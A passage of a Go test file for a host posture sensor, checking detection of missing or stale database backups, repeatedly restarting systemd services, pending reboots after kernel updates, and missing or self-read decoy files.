	f.age("/var/spool/cron/crontabs/alice", 99*24*time.Hour)
	f.age("/var/log/pg.log", 5*24*time.Hour)
	f.age("/var/log/r.log", 9*24*time.Hour) // weekly
	f.want(sensorevent.CheckBackups, "backup_failed cron: mysqldump.sh", "backup_stale cron: pg_backup.sh")
}

func TestDatabaseWithoutBackup(t *testing.T) {
	f := newFake(t, map[string]string{"/var/lib/postgresql/16/main/PG_VERSION": "16"})
	f.proc("", "postgres", []string{"/usr/lib/postgresql/16/bin/postgres", "-D", "/var/lib/postgresql/16/main"})
	f.proc("", "redis-server", []string{"redis-server 127.0.0.1:6379"})
	f.age("/var/lib/postgresql/16/main/PG_VERSION", 2*24*time.Hour)
	f.want(sensorevent.CheckBackups) // just installed
	f.age("/var/lib/postgresql/16/main/PG_VERSION", 20*24*time.Hour)
	f.want(sensorevent.CheckBackups, "backup_missing PostgreSQL")
	f.put("/etc/cron.daily/pgbackup", "")
	f.want(sensorevent.CheckBackups, "backup_local_only host")
	f.put("/etc/cron.daily/pgbackup", "#!/bin/sh\npg_dump shop | gzip >/srv/x.gz\nrclone copy /srv/x.gz remote:backup\n")
	f.want(sensorevent.CheckBackups)
}

func TestServices(t *testing.T) {
	f := newFake(t, nil)
	n := 3
	f.Systemctl = func(context.Context, ...string) (string, error) {
		return fmt.Sprintf("Id=shop.service\nNRestarts=%d\nActiveState=activating\nResult=exit-code\n\nId=x.service\nNRestarts=0\nActiveState=failed\nResult=start-limit-hit\n\nId=z.service\nNRestarts=5\nActiveState=failed\nResult=exit-code\nRestart=always\n\nId=once.service\nNRestarts=0\nActiveState=failed\nResult=exit-code\nRestart=no\n\nId=y.service\nNRestarts=900\nActiveState=active\nResult=success\n", n), nil
	}
	f.want(sensorevent.CheckServices, "service_restarts x.service", "service_restarts z.service") // nothing to compare with yet
	f.now, n = f.now.Add(time.Hour), 400
	f.want(sensorevent.CheckServices, "service_restarts shop.service", "service_restarts x.service", "service_restarts z.service")
	f.now, n = f.now.Add(time.Hour), 402 // y has 900 from long ago
	f.want(sensorevent.CheckServices, "service_restarts x.service", "service_restarts z.service")
	f.now, n = f.now.Add(time.Hour), 15 // started by hand, and it goes on
	f.want(sensorevent.CheckServices, "service_restarts shop.service", "service_restarts x.service", "service_restarts z.service")
	f.Systemctl = nil
	if _, p := f.check(sensorevent.CheckServices); p.Complete {
		t.Fatal("complete without systemd")
	}
}

func TestReboot(t *testing.T) {
	f := newFake(t, map[string]string{"/proc/sys/kernel/osrelease": "6.8.0-1\n", "/boot/vmlinuz-6.8.0-1": ""})
	f.put("/proc/stat", fmt.Sprintf("btime %d\n", time.Now().Add(-time.Hour).Unix()))
	f.want(sensorevent.CheckReboot)
	f.put("/boot/vmlinuz-6.8.0-2", "")
	f.want(sensorevent.CheckReboot, "reboot_pending host")
	f.put("/proc/stat", fmt.Sprintf("btime %d\n", time.Now().Add(time.Hour).Unix())) // restarted since, with the old one on purpose
	f.want(sensorevent.CheckReboot)
	f.put("/run/reboot-required", "")
	f.want(sensorevent.CheckReboot, "reboot_pending host")
}

func TestDecoys(t *testing.T) {
	f := newFake(t, map[string]string{"/root/passwords.txt": "x"})
	f.want(sensorevent.CheckDecoys)
	f.Decoys = []string{"/root/passwords.txt", "/srv/id_rsa"}
	f.want(sensorevent.CheckDecoys, "decoy_missing /srv/id_rsa")
	f.SelfRead = []string{"/srv/id_rsa"}
	if _, p := f.check(sensorevent.CheckDecoys); p.Complete {
		t.Fatal("a decoy the sensor reads itself was taken")
	}
}

// A check that breaks says so, and says nothing about what it found before.
func TestACheckThatBreaks(t *testing.T) {
	f := newFake(t, nil)
	p, ok := f.Run(context.Background(), Check{Name: "x", run: func(*Host, context.Context, *result) error { panic("no") }})
	if !ok || p.Complete || p.Error == "" {
		t.Fatalf("%+v", p)
	}
	p, _ = f.Run(context.Background(), Check{Name: "x", run: func(_ *Host, _ context.Context, r *result) error {
		for i := range sensorevent.MaxPostureItems + 1 {
			r.add("s", fmt.Sprint(i), "", "")
		}
		return nil
	}})
	if p.Complete || len(p.Items) != sensorevent.MaxPostureItems {
		t.Fatalf("%v %d", p.Complete, len(p.Items))
	}
}
